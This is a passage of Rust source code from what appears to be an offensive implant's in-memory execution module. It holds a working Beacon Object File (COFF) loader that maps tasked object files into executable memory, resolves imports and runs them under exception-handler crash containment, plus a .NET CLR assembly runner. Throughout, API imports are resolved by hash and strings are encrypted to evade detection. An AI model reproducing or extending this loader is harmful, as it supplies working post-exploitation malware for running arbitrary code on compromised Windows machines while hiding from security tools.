            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"FlushInstructionCache")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(process, addr, size) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetCurrentProcess() -> *mut c_void {
        type F = unsafe extern "system" fn() -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentProcess")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GetCurrentThreadId() -> u32 {
        type F = unsafe extern "system" fn() -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetCurrentThreadId")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn ExitThread(code: u32) -> ! {
        type F = unsafe extern "system" fn(u32) -> !;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ExitThread")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        // ExitThread cannot fail-return (its signature is `-> !`): park
        // the thread instead of killing the process.
        if p == 0 {
            loop { std::thread::sleep(std::time::Duration::from_secs(3600)); }
        }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(code) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn AddVectoredExceptionHandler(first: u32, handler: unsafe extern "system" fn(*mut EXCEPTION_POINTERS) -> i32) -> *mut c_void {
        type F = unsafe extern "system" fn(u32, unsafe extern "system" fn(*mut EXCEPTION_POINTERS) -> i32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"AddVectoredExceptionHandler")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(first, handler) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn RemoveVectoredExceptionHandler(handle: *mut c_void) -> u32 {
        type F = unsafe extern "system" fn(*mut c_void) -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"RemoveVectoredExceptionHandler")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(handle) }
    }

    // ── VEH types for BOF crash containment ───────────────────────────
    #[repr(C)]
    struct EXCEPTION_RECORD { exception_code: u32, _rest: [u8; 148] }
    #[repr(C)]
    struct EXCEPTION_POINTERS { exception_record: *mut EXCEPTION_RECORD, _context: *mut c_void }

    // NTSTATUS exception codes - OS-fixed (winnt.h), not mirrored by the
    // typed FFI config, so they stay const.
    const EXCEPTION_ACCESS_VIOLATION: u32 = 0xC0000005;
    const EXCEPTION_INT_DIVIDE_BY_ZERO: u32 = 0xC0000094;
    const EXCEPTION_STACK_OVERFLOW: u32 = 0xC00000FD;
    const EXCEPTION_ILLEGAL_INSTRUCTION: u32 = 0xC000001D;
    const EXCEPTION_PRIV_INSTRUCTION: u32 = 0xC0000096;
    const EXCEPTION_IN_PAGE_ERROR: u32 = 0xC0000006;
    const EXCEPTION_DATATYPE_MISALIGNMENT: u32 = 0x80000002;
    const EXCEPTION_CONTINUE_SEARCH: i32 = 0;

    /// Process-wide set of thread IDs currently executing BOFs.
    /// The VEH handler checks this to avoid interfering with non-BOF threads.
    fn bof_thread_ids() -> &'static Mutex<HashSet<u32>> {
        static IDS: OnceLock<Mutex<HashSet<u32>>> = OnceLock::new();
        IDS.get_or_init(|| Mutex::new(HashSet::new()))
    }

    /// VEH handler: catches hardware exceptions ONLY on registered BOF threads,
    /// terminates just that thread via ExitThread so the agent survives.
    ///
    /// IMPORTANT: std::panic::catch_unwind does NOT catch hardware exceptions
    /// (segfaults, access violations, illegal instructions). It only catches
    /// Rust-level panics. This VEH is the mechanism that actually contains
    /// hardware faults from native C/C++ BOF code.
    unsafe extern "system" fn bof_veh_handler(info: *mut EXCEPTION_POINTERS) -> i32 {
        let tid = GetCurrentThreadId();
        let is_bof = bof_thread_ids()
            .lock()
            .map(|set| set.contains(&tid))
            .unwrap_or(false);
        if !is_bof {
            return EXCEPTION_CONTINUE_SEARCH;
        }
        let code = (*(*info).exception_record).exception_code;
        // Catch all hardware exception types that BOFs can trigger.
        // The original code only caught 3, letting illegal instructions
        // and other faults crash the entire agent process.
        if code == EXCEPTION_ACCESS_VIOLATION
            || code == EXCEPTION_INT_DIVIDE_BY_ZERO
            || code == EXCEPTION_STACK_OVERFLOW
            || code == EXCEPTION_ILLEGAL_INSTRUCTION
            || code == EXCEPTION_PRIV_INSTRUCTION
            || code == EXCEPTION_IN_PAGE_ERROR
            || code == EXCEPTION_DATATYPE_MISALIGNMENT
        {
            if let Ok(mut set) = bof_thread_ids().lock() {
                set.remove(&tid);
            }
            ExitThread(code);
        }
        EXCEPTION_CONTINUE_SEARCH
    }

    // MEM_* / PAGE_* are read from config().ffi_windows at runtime (values
    // mirror winnt.h). COFF relocation tags live in crate::config_consts
    // because they are used as match patterns.

    // Minimal COFF header structures
    #[repr(C, packed)]
    #[derive(Copy, Clone)]
    struct CoffHeader {
        machine: u16,
        number_of_sections: u16,
        time_date_stamp: u32,
        pointer_to_symbol_table: u32,
        number_of_symbols: u32,
        size_of_optional_header: u16,
        characteristics: u16,
    }

    #[repr(C, packed)]
    #[derive(Copy, Clone)]
    struct CoffSection {
        name: [u8; 8],
        virtual_size: u32,
        virtual_address: u32,
        size_of_raw_data: u32,
        pointer_to_raw_data: u32,
        pointer_to_relocations: u32,
        _pointer_to_linenumbers: u32,
        number_of_relocations: u16,
        _number_of_linenumbers: u16,
        characteristics: u32,
    }

    #[repr(C, packed)]
    #[derive(Copy, Clone)]
    struct CoffReloc {
        virtual_address: u32,
        symbol_table_index: u32,
        reloc_type: u16,
    }

    #[repr(C, packed)]
    #[derive(Copy, Clone)]
    struct CoffSymbol {
        name: [u8; 8],
        value: u32,
        section_number: i16,
        sym_type: u16,
        storage_class: u8,
        number_of_aux_symbols: u8,
    }

    /// Load and execute a BOF (COFF object file).
    ///
    /// The BOF must export a function named `go` with signature:
    /// `void go(char* args, int args_len)`
    ///
    /// `args_data` is passed verbatim to the `go` function.
    pub unsafe fn run_bof(coff_bytes: &[u8], args_data: &[u8]) -> Result<String, String> {
        // Win32 allocation/protection flags from the typed FFI config
        // (defaults match winnt.h). Fetched once per call.
        let ffi = &crate::config::config().ffi_windows;

        if coff_bytes.len() < mem::size_of::<CoffHeader>() {
            return Err(aes_str!("COFF too small"));
        }

        let header = *(coff_bytes.as_ptr() as *const CoffHeader);
        if header.machine != 0x8664 { return Err(aes_str!("Only x64 COFF supported")); }

        let num_sections = header.number_of_sections as usize;
        let sections_offset = mem::size_of::<CoffHeader>() + header.size_of_optional_header as usize;

        // ── Up-front bounds validation ──────────────────────────────────
        // Every offset in a COFF comes from tasking-supplied bytes. Validate
        // all table extents against coff_bytes.len() BEFORE allocating, so a
        // malformed object can't drive out-of-bounds table reads (the old code
        // read the section/symbol/relocation tables completely unchecked).

        // Section table: [sections_offset, sections_offset + num_sections * 40)
        let sec_table_bytes = num_sections
            .checked_mul(mem::size_of::<CoffSection>())
            .ok_or_else(|| aes_str!("COFF section table size overflow"))?;
        if sections_offset.checked_add(sec_table_bytes).map_or(true, |end| end > coff_bytes.len()) {
            return Err(aes_str!("COFF section table out of bounds"));
        }

        // Symbol table: [sym_table_offset, string_table_offset), 18 bytes/symbol.
        // The string table begins immediately after the symbol table.
        let sym_table_offset = header.pointer_to_symbol_table as usize;
        let num_symbols = header.number_of_symbols as usize;
        let sym_table_bytes = num_symbols
            .checked_mul(18) // 18 bytes per symbol
            .ok_or_else(|| aes_str!("COFF symbol table size overflow"))?;
        let string_table_offset = sym_table_offset
            .checked_add(sym_table_bytes)
            .ok_or_else(|| aes_str!("COFF symbol table offset overflow"))?;
        if string_table_offset > coff_bytes.len() {
            return Err(aes_str!("COFF symbol table out of bounds"));
        }

        // Per-section relocation tables (reads validated once, up front).
        for i in 0..num_sections {
            let sec = *(coff_bytes.as_ptr().add(sections_offset + i * mem::size_of::<CoffSection>()) as *const CoffSection);
            let num_relocs = sec.number_of_relocations as usize;
            if num_relocs == 0 { continue; }
            let reloc_bytes = num_relocs
                .checked_mul(mem::size_of::<CoffReloc>())
                .ok_or_else(|| aes_str!("COFF relocation table size overflow"))?;
            let reloc_end = (sec.pointer_to_relocations as usize)
                .checked_add(reloc_bytes)
                .ok_or_else(|| aes_str!("COFF relocation table offset overflow"))?;
            if reloc_end > coff_bytes.len() {
                return Err(aes_str!("COFF relocation table out of bounds"));
            }
        }

        // Per-section in-memory footprint. This MUST be identical in the
        // sizing pass and the copy/relocation passes: the old code summed
        // `(raw > 0) ? raw: virtual` here but advanced the copy pass by
        // `max(raw, virtual)` - sections with virtual_size > size_of_raw_data > 0
        // made the copy and relocation writes run past the allocation.
        let section_footprint = |sec: &CoffSection| -> usize {
            let span = (sec.size_of_raw_data as usize).max(sec.virtual_size as usize);
            (span + 0xFFF) & !0xFFF // page-align
        };

        // First pass: compute total allocation size.
        // (num_sections <= u16::MAX and each footprint < 2^33, so the sum
        // cannot overflow usize on 64-bit.)
        let mut total_size = 0usize;
        for i in 0..num_sections {
            let sec = *(coff_bytes.as_ptr().add(sections_offset + i * mem::size_of::<CoffSection>()) as *const CoffSection);
            total_size += section_footprint(&sec);
        }

        // Allocate one big RWX block for simplicity.
        // Extra page at the end serves as a trampoline table for REL32 relocations
        // where the target is >2GB away (i32 overflow).
        const TRAMPOLINE_SIZE: usize = 14; // mov rax, imm64 (10) + jmp rax (2) + padding (2)
        const MAX_TRAMPOLINES: usize = 256;
        let trampoline_area = (MAX_TRAMPOLINES * TRAMPOLINE_SIZE + 0xFFF) & !0xFFF;
        let alloc_size = total_size + trampoline_area;

        // Try to allocate near ntdll (where most BOF imports live) to keep
        // REL32 relocations within ±2GB and minimize expensive trampoline usage.
        // If the preferred allocation fails, fall back to any address.
        let ntdll_name = std::ffi::CString::new(aes_str!("ntdll.dll")).unwrap();
        let ntdll_base = GetModuleHandleA(ntdll_name.as_ptr());
        let mut base = ptr::null_mut();
        if !ntdll_base.is_null() {
            // Scan downward from ntdll in 64KB increments (VirtualAlloc alignment)
            for offset in (1..=512).map(|i| i * 0x10000usize) {
                let try_addr = (ntdll_base as usize).saturating_sub(offset) as *mut c_void;
                let result = VirtualAlloc(try_addr, alloc_size, ffi.mem_commit | ffi.mem_reserve, ffi.page_execute_readwrite);
                if !result.is_null() {
                    base = result;
                    break;
                }
            }
        }
        // Fallback: let the OS pick any address
        if base.is_null() {
            base = VirtualAlloc(ptr::null_mut(), alloc_size, ffi.mem_commit | ffi.mem_reserve, ffi.page_execute_readwrite);
        }
        if base.is_null() { return Err(aes_str!("VirtualAlloc failed for BOF")); }
        let mut trampoline_offset = total_size; // first trampoline starts right after sections

        let mut section_data: Vec<(*mut u8, usize)> = Vec::new();
        let mut current_offset = 0usize;
        for i in 0..num_sections {
            let sec = *(coff_bytes.as_ptr().add(sections_offset + i * mem::size_of::<CoffSection>()) as *const CoffSection);
            let raw_size = sec.size_of_raw_data as usize;
            let aligned = section_footprint(&sec);
            // current_offset is the sum of the same footprints that produced
            // total_size, and raw_size <= aligned, so this stays inside the
            // allocation.
            let sec_base = (base as *mut u8).add(current_offset);

            if raw_size > 0 {
                let src = sec.pointer_to_raw_data as usize;
                if src.checked_add(raw_size).map_or(false, |end| end <= coff_bytes.len()) {
                    ptr::copy_nonoverlapping(
                        coff_bytes.as_ptr().add(src),
                        sec_base,
                        raw_size,
                    );
                } else {
                    // Malformed section raw-data pointer: fail closed instead
                    // of silently running a half-mapped BOF.
                    VirtualFree(base, 0, ffi.mem_release);
                    return Err(aes_str!("COFF section raw data out of bounds"));
                }
            }

            section_data.push((sec_base, aligned));
            current_offset += aligned;
        }

        // Symbol/string-table offsets were validated up front.
        let get_symbol_name = |sym: &CoffSymbol| -> Option<String> {
            if sym.name[0..4] == [0, 0, 0, 0] {
                // Name is in the string table. The offset is untrusted: the old
                // code sliced `coff_bytes[start..]` unchecked (panic -> abort with
                // panic="abort", killing the implant). Bounds-check the start and
                // scan for the NUL terminator WITHIN the buffer.
                let str_offset = u32::from_le_bytes([sym.name[4], sym.name[5], sym.name[6], sym.name[7]]) as usize;
                let start = string_table_offset.checked_add(str_offset)?;
                if start > coff_bytes.len() { return None; }
                let tail = &coff_bytes[start..];
                let end = tail.iter().position(|&b| b == 0).unwrap_or(tail.len());
                Some(String::from_utf8_lossy(&tail[..end]).to_string())
            } else {
                let end = sym.name.iter().position(|&b| b == 0).unwrap_or(8);
                Some(String::from_utf8_lossy(&sym.name[..end]).to_string())
            }
        };

        // Build symbol address map (symbol-table reads are in bounds - validated above)
        let mut symbol_addrs: Vec<u64> = Vec::with_capacity(num_symbols);
        let mut go_addr: Option<*const u8> = None;
        let mut i = 0;
        while i < num_symbols {
            let sym = *(coff_bytes.as_ptr().add(sym_table_offset + i * 18) as *const CoffSymbol);
            let name = match get_symbol_name(&sym) {
                Some(n) => n,
                None => {
                    VirtualFree(base, 0, ffi.mem_release);
                    return Err(aes_str!("COFF string table out of bounds"));
                }
            };

            let addr = if sym.section_number > 0 {
                let sec_idx = (sym.section_number - 1) as usize;
                if sec_idx < section_data.len() {
                    section_data[sec_idx].0 as u64 + sym.value as u64
                } else { 0 }
            } else if sym.section_number == 0 && sym.storage_class == 2 {
                // External symbol: resolve via GetProcAddress
                // BOF convention: __imp_LIBRARY$FunctionName
                let resolved = resolve_bof_import(&name);
                resolved.unwrap_or(0)
            } else { 0 };

            if name == aes_str!("go") || name == aes_str!("_go") {
                go_addr = Some(addr as *const u8);
            }

            symbol_addrs.push(addr);
            i += 1 + sym.number_of_aux_symbols as usize;
            // Pad symbol_addrs for aux symbols
            for _ in 0..sym.number_of_aux_symbols {
                symbol_addrs.push(0);
            }
        }

        // Process relocations (section and relocation table reads are in
        // bounds - validated up front)
        for i in 0..num_sections {
            let sec = *(coff_bytes.as_ptr().add(sections_offset + i * mem::size_of::<CoffSection>()) as *const CoffSection);
            let num_relocs = sec.number_of_relocations as usize;
            if num_relocs == 0 { continue; }

            let reloc_base = sec.pointer_to_relocations as usize;
            let sec_base = section_data[i].0;
            let sec_footprint = section_data[i].1;

            for r in 0..num_relocs {
                let reloc = *(coff_bytes.as_ptr().add(reloc_base + r * mem::size_of::<CoffReloc>()) as *const CoffReloc);
                let sym_idx = reloc.symbol_table_index as usize;
                if sym_idx >= symbol_addrs.len() { continue; }
                let sym_addr = symbol_addrs[sym_idx];

                // The patch site comes from a raw u32 in untrusted input - the
                // old code wrote through it with no bounds check (OOB write).
                // Validate it against THIS section's allocated footprint first.
                let patch_rva = reloc.virtual_address as usize;
                let patch_size = match reloc.reloc_type {
                    crate::config_consts::IMAGE_REL_AMD64_ADDR64 => 8usize,
                    crate::config_consts::IMAGE_REL_AMD64_ADDR32NB
                        | crate::config_consts::IMAGE_REL_AMD64_REL32 => 4usize,
                    _ => continue, // Skip unsupported relocation types
                };
                if patch_rva.checked_add(patch_size).map_or(true, |end| end > sec_footprint) {
                    VirtualFree(base, 0, ffi.mem_release);
                    // NB: use the local `patch_rva` copy - referencing the packed
                    // field `reloc.virtual_address` directly (as format! does)
                    // is E0793 undefined behavior.
                    return Err(format!(
                        "{}: {} {} rva 0x{:X}",
                        aes_str!("BOF relocation site out of bounds"), aes_str!("section"), i + 1, patch_rva
                    ));
                }
                let patch_site = sec_base.add(patch_rva);

                match reloc.reloc_type {
                    crate::config_consts::IMAGE_REL_AMD64_ADDR64 => {
                        *(patch_site as *mut u64) = sym_addr;
                    }
                    crate::config_consts::IMAGE_REL_AMD64_ADDR32NB => {
                        let rva = (sym_addr as i64 - base as i64) as i32;
                        *(patch_site as *mut i32) = rva;
                    }
                    crate::config_consts::IMAGE_REL_AMD64_REL32 => {
                        let distance = sym_addr as i64 - (patch_site as i64 + 4);
                        if distance >= i32::MIN as i64 && distance <= i32::MAX as i64 {
                            // Distance fits in i32 - direct relative patch
                            *(patch_site as *mut i32) = distance as i32;
                        } else {
                            // Distance exceeds ±2GB - emit a trampoline stub:
                            // mov rax, <abs_addr> ; 48 B8 <8 bytes>
                            // jmp rax ; FF E0
                            // Then patch the REL32 to point to the trampoline.
                            if trampoline_offset + TRAMPOLINE_SIZE <= alloc_size {
                                let tramp = (base as *mut u8).add(trampoline_offset);
                                *tramp = 0x48;
                                *tramp.add(1) = 0xB8;
                                *(tramp.add(2) as *mut u64) = sym_addr;
                                *tramp.add(10) = 0xFF;
                                *tramp.add(11) = 0xE0;

                                let tramp_dist = tramp as i64 - (patch_site as i64 + 4);
                                *(patch_site as *mut i32) = tramp_dist as i32;
                                trampoline_offset += TRAMPOLINE_SIZE;
                            } else {
                                VirtualFree(base, 0, ffi.mem_release);
                                return Err(format!(
                                    "{} ({} {}). {} 0x{:X} {} 0x{:X}.",
                                    aes_str!("BOF relocation failed: trampoline table exhausted"), MAX_TRAMPOLINES, aes_str!("used"),
                                    aes_str!("Target"), sym_addr, aes_str!("is >2GB from BOF at"), base as u64
                                ));
                            }
                        }
                    }
                    _ => {} // unreachable - unsupported types skipped above
                }
            }
        }

        FlushInstructionCache(GetCurrentProcess(), base, alloc_size);

        // Execute `go`
        let go = match go_addr {
            Some(addr) if !addr.is_null() => addr,
            _ => {
                VirtualFree(base, 0, ffi.mem_release);
                return Err(aes_str!("Symbol 'go' not found in BOF"));
            }
        };

        // Run in a dedicated OS thread with a Vectored Exception Handler (VEH)
        // to contain hardware exceptions (access violations, segfaults).
        //
        // TRADEOFF: If the BOF crashes, ExitThread bypasses Rust destructors.
        // This can leave the global allocator's internal lock permanently held,
        // which would deadlock future allocations. We mitigate this by:
        // 1. Releasing all our own locks BEFORE calling go()
        // 2. Using unwrap_or_else(|e| e.into_inner()) on our Mutexes to
        // recover from poisoning
        // The global allocator risk is inherent to any native code execution.
        // True isolation would require a separate process (too expensive for BOFs).
        let args_ptr = args_data.as_ptr() as usize;
        let args_len = args_data.len() as i32;
        let go_addr = go as usize;

        let handle = std::thread::spawn(move || -> Result<(), String> {
            unsafe {
                let tid = GetCurrentThreadId();
                // Register this thread - lock is released immediately after insert
                {
                    bof_thread_ids().lock().unwrap_or_else(|e| e.into_inner()).insert(tid);
                }
                // VEH is registered AFTER the lock is released - no locks held from here
                let veh = AddVectoredExceptionHandler(1, bof_veh_handler);

                // Two layers of crash containment:
                // 1. VEH (above): catches HARDWARE exceptions (segfaults, illegal
                // instructions, etc.) by calling ExitThread on this thread.
                // catch_unwind does NOT catch these - only VEH does.
                // 2. catch_unwind: catches RUST panics (if the BOF triggers one
                // through FFI boundary, or if Rust code panics before/after go()).
                let result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                    type GoFn = unsafe extern "C" fn(*const u8, i32);
                    let go_fn: GoFn = mem::transmute(go_addr);
                    go_fn(args_ptr as *const u8, args_len);
                }));

                // Normal return - unregister this thread and remove handler
                bof_thread_ids().lock().unwrap_or_else(|e| e.into_inner()).remove(&tid);
                RemoveVectoredExceptionHandler(veh);

                match result {
                    Ok(_) => Ok(()),
                    Err(_) => Err(aes_str!("BOF panicked during execution")),
                }
            }
        });

        // thread::join returns Err if the thread panicked OR was killed (VEH ExitThread)
        let bof_result = match handle.join() {
            Ok(Ok(_)) => Ok(aes_str!("BOF executed successfully")),
            Ok(Err(e)) => Err(e),
            Err(_) => Err(aes_str!("BOF crashed (hardware exception caught by VEH, thread terminated)")),
        };

        // CRITICAL: Do NOT VirtualFree immediately. BOFs commonly spawn async
        // background threads (CreateThread) that continue executing code from
        // the mapped COFF after go() returns. Freeing the memory here would
        // unmap their code mid-execution -> access violation.
        //
        // Deferred cleanup: wait on a background thread for a grace period,
        // then free. Long-running BOF extensions that outlive the grace period
        // should use the Rhai extension system instead.
        let base_addr = base as usize; // usize is Send; raw pointers are not
        std::thread::spawn(move || {
            std::thread::sleep(std::time::Duration::from_secs(30));
            VirtualFree(base_addr as *mut c_void, 0, ffi.mem_release);
        });

        bof_result
    }

    /// Resolve BOF import convention: `__imp_KERNEL32$CreateFileA`
    fn resolve_bof_import(name: &str) -> Option<u64> {
        let stripped = name.strip_prefix(&aes_str!("__imp_"))?;
        let (lib, func) = stripped.split_once('$')?;
        let lib_cstr = std::ffi::CString::new(format!("{}{}", lib, aes_str!(".dll"))).ok()?;
        let func_cstr = std::ffi::CString::new(func).ok()?;
        unsafe {
            let h = LoadLibraryA(lib_cstr.as_ptr());
            if h.is_null() { return None; }
            let p = GetProcAddress(h, func_cstr.as_ptr());
            if p.is_null() { None } else { Some(p as u64) }
        }
    }
}

#[cfg(not(all(target_os = "windows", feature = "dep-injection")))]
pub mod bof {
    #[allow(unused_imports)]
    use super::{aes_str, strcrypt_rt};

    pub unsafe fn run_bof(_coff_bytes: &[u8], _args_data: &[u8]) -> Result<String, String> {
        #[cfg(target_os = "windows")]
        return Err(crate::agent::scripting::depstub::dep_missing_error(
            crate::agent::scripting::depstub::DEP_INJECTIONPACK,
            "inmem:bof",
        ));
        #[cfg(not(target_os = "windows"))]
        Err(aes_str!("BOF execution is Windows-only"))
    }
}

// ────────────────────────────────────────────────────────────────────────
// 3. .NET ASSEMBLY RUNNER (Windows CLR hosting)
// ────────────────────────────────────────────────────────────────────────

#[cfg(all(target_os = "windows", feature = "dep-injection"))]
pub mod dotnet {
    use super::{aes_str, strcrypt_rt};
    use std::ffi::c_void;
    use std::ptr;

    // CLR COM interface GUIDs and vtable offsets.
    // We use ICLRMetaHost -> ICLRRuntimeInfo -> ICLRRuntimeHost to execute
    // a managed assembly via ExecuteInDefaultAppDomain.
    // GUIDs are OS/COM-fixed (mscoree.h) - not tunables, so they stay const.

    #[repr(C)]
    struct GUID { data1: u32, data2: u16, data3: u16, data4: [u8; 8] }

    const CLSID_CLR_META_HOST: GUID = GUID {
        data1: 0x9280188d, data2: 0x0e8e, data3: 0x4867,
        data4: [0xb3, 0x0c, 0x7f, 0xa8, 0x38, 0x84, 0xe8, 0xde],
    };
    const IID_ICLR_META_HOST: GUID = GUID {
        data1: 0xD332DB9E, data2: 0xB9B3, data3: 0x4125,
        data4: [0x82, 0x07, 0xA1, 0x48, 0x84, 0xF5, 0x32, 0x16],
    };
    // Correct IID_ICLR_RUNTIME_INFO (BD39D1D2-BA2F-486A-AD0F-4031D7BE2AFC).
    // the data4 tail was corrupted ([.. 89 B0 B4 B0 CB 46 68 91]) which
    // made ICLRMetaHost::GetRuntime fail with 0x80131700 and inmem:dotnet
    // unusable. The GUID below is byte-exact from the CLR metadata spec.
    const IID_ICLR_RUNTIME_INFO: GUID = GUID {
        data1: 0xBD39D1D2, data2: 0xBA2F, data3: 0x486A,
        data4: [0xAD, 0x0F, 0x40, 0x31, 0xD7, 0xBE, 0x2A, 0xFC],
    };
    const CLSID_CLR_RUNTIME_HOST: GUID = GUID {
        data1: 0x90F1A06E, data2: 0x7712, data3: 0x4762,
        data4: [0x86, 0xB5, 0x7A, 0x5E, 0xBA, 0x6B, 0xDB, 0x02],
    };
    const IID_ICLR_RUNTIME_HOST: GUID = GUID {
        data1: 0x90F1A06C, data2: 0x7712, data3: 0x4762,
        data4: [0x86, 0xB5, 0x7A, 0x5E, 0xBA, 0x6B, 0xDB, 0x02],
    };

    type HRESULT = i32;

    /// Lazily resolved from mscoree.dll by name hash (import-table hygiene).
    unsafe fn CLRCreateInstance(clsid: *const GUID, iid: *const GUID, ppv: *mut *mut c_void) -> HRESULT {
        type F = unsafe extern "system" fn(*const GUID, *const GUID, *mut *mut c_void) -> HRESULT;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"mscoree.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CLRCreateInstance")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return -1; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(clsid, iid, ppv) }
    }

    /// Execute a .NET assembly via CLR hosting (ExecuteInDefaultAppDomain).
    ///
    /// **NOTE**: Despite being in the `inmem` module, this API requires the
    /// assembly to exist as a file on disk. ExecuteInDefaultAppDomain is a
    /// COM API that takes a file path, NOT a byte array. For true in-memory
    /// .NET execution, use `Assembly.Load(byte[])` via raw COM vtable calls
    /// to the AppDomain interface (not implemented here).
    ///
    /// The assembly must have a class with a static method matching:
    /// `static int MethodName(string args)`
    ///
    /// Parameters:
    /// - `assembly_path`: path to the .NET DLL **on disk**
    /// - `type_name`: fully qualified type (e.g. "MyNamespace.MyClass")
    /// - `method_name`: method to call (e.g. "Execute")
    /// - `argument`: string argument passed to the method
    /// - `runtime_version`: CLR version (e.g. "v4.0.30319")
    pub unsafe fn run_assembly(
        assembly_path: &str,
        type_name: &str,
        method_name: &str,
        argument: &str,
        runtime_version: &str,
    ) -> Result<String, String> {
        // 1. Create ICLRMetaHost
        let mut meta_host: *mut c_void = ptr::null_mut();
        let hr = CLRCreateInstance(&CLSID_CLR_META_HOST, &IID_ICLR_META_HOST, &mut meta_host);
        if super::hresult_failed(hr) { return Err(format!("{}: 0x{:08X}", aes_str!("CLRCreateInstance failed"), hr)); }

        // Convert strings to wide (UTF-16)
        let runtime_ver_wide: Vec<u16> = runtime_version.encode_utf16().chain(std::iter::once(0)).collect();
        let assembly_wide: Vec<u16> = assembly_path.encode_utf16().chain(std::iter::once(0)).collect();
        let type_wide: Vec<u16> = type_name.encode_utf16().chain(std::iter::once(0)).collect();
        let method_wide: Vec<u16> = method_name.encode_utf16().chain(std::iter::once(0)).collect();
        let arg_wide: Vec<u16> = argument.encode_utf16().chain(std::iter::once(0)).collect();

        // 2. Get ICLRRuntimeInfo via ICLRMetaHost::GetRuntime
        // vtable index 3 (after QueryInterface, AddRef, Release)
        let meta_vtable = *(meta_host as *const *const *const c_void);
        let get_runtime: unsafe extern "system" fn(
            *mut c_void, *const u16, *const GUID, *mut *mut c_void
        ) -> HRESULT = std::mem::transmute(*meta_vtable.add(3));

        let mut runtime_info: *mut c_void = ptr::null_mut();
        let hr = get_runtime(meta_host, runtime_ver_wide.as_ptr(), &IID_ICLR_RUNTIME_INFO, &mut runtime_info);
        if super::hresult_failed(hr) { return Err(format!("{}: 0x{:08X}", aes_str!("GetRuntime failed"), hr)); }

        // 3. Get ICLRRuntimeHost via ICLRRuntimeInfo::GetInterface
        // vtable index 9
        let ri_vtable = *(runtime_info as *const *const *const c_void);
        let get_interface: unsafe extern "system" fn(
            *mut c_void, *const GUID, *const GUID, *mut *mut c_void
        ) -> HRESULT = std::mem::transmute(*ri_vtable.add(9));

        let mut runtime_host: *mut c_void = ptr::null_mut();
        let hr = get_interface(runtime_info, &CLSID_CLR_RUNTIME_HOST, &IID_ICLR_RUNTIME_HOST, &mut runtime_host);
        if super::hresult_failed(hr) { return Err(format!("{}: 0x{:08X}", aes_str!("GetInterface failed"), hr)); }

        // 4. Start the CLR
        let rh_vtable = *(runtime_host as *const *const *const c_void);
        let start: unsafe extern "system" fn(*mut c_void) -> HRESULT = std::mem::transmute(*rh_vtable.add(3));
        let hr = start(runtime_host);
        if super::hresult_failed(hr) && hr != 1 { // 1 = already started
            return Err(format!("{}: 0x{:08X}", aes_str!("CLR Start failed"), hr));
        }

        // 5. ExecuteInDefaultAppDomain (vtable index 11)
        let execute: unsafe extern "system" fn(
            *mut c_void, *const u16, *const u16, *const u16, *const u16, *mut u32
        ) -> HRESULT = std::mem::transmute(*rh_vtable.add(11));

        let mut return_value: u32 = 0;
        let hr = execute(
            runtime_host,
            assembly_wide.as_ptr(),
            type_wide.as_ptr(),
            method_wide.as_ptr(),
            arg_wide.as_ptr(),
            &mut return_value,
        );

        if super::hresult_failed(hr) {
            Err(format!("{}: 0x{:08X}", aes_str!("ExecuteInDefaultAppDomain failed"), hr))
        } else {
            Ok(format!("{}: {}", aes_str!(".NET assembly executed, return value"), return_value))
        }
    }
}

#[cfg(not(all(target_os = "windows", feature = "dep-injection")))]
pub mod dotnet {
    #[allow(unused_imports)]
    use super::{aes_str, strcrypt_rt};

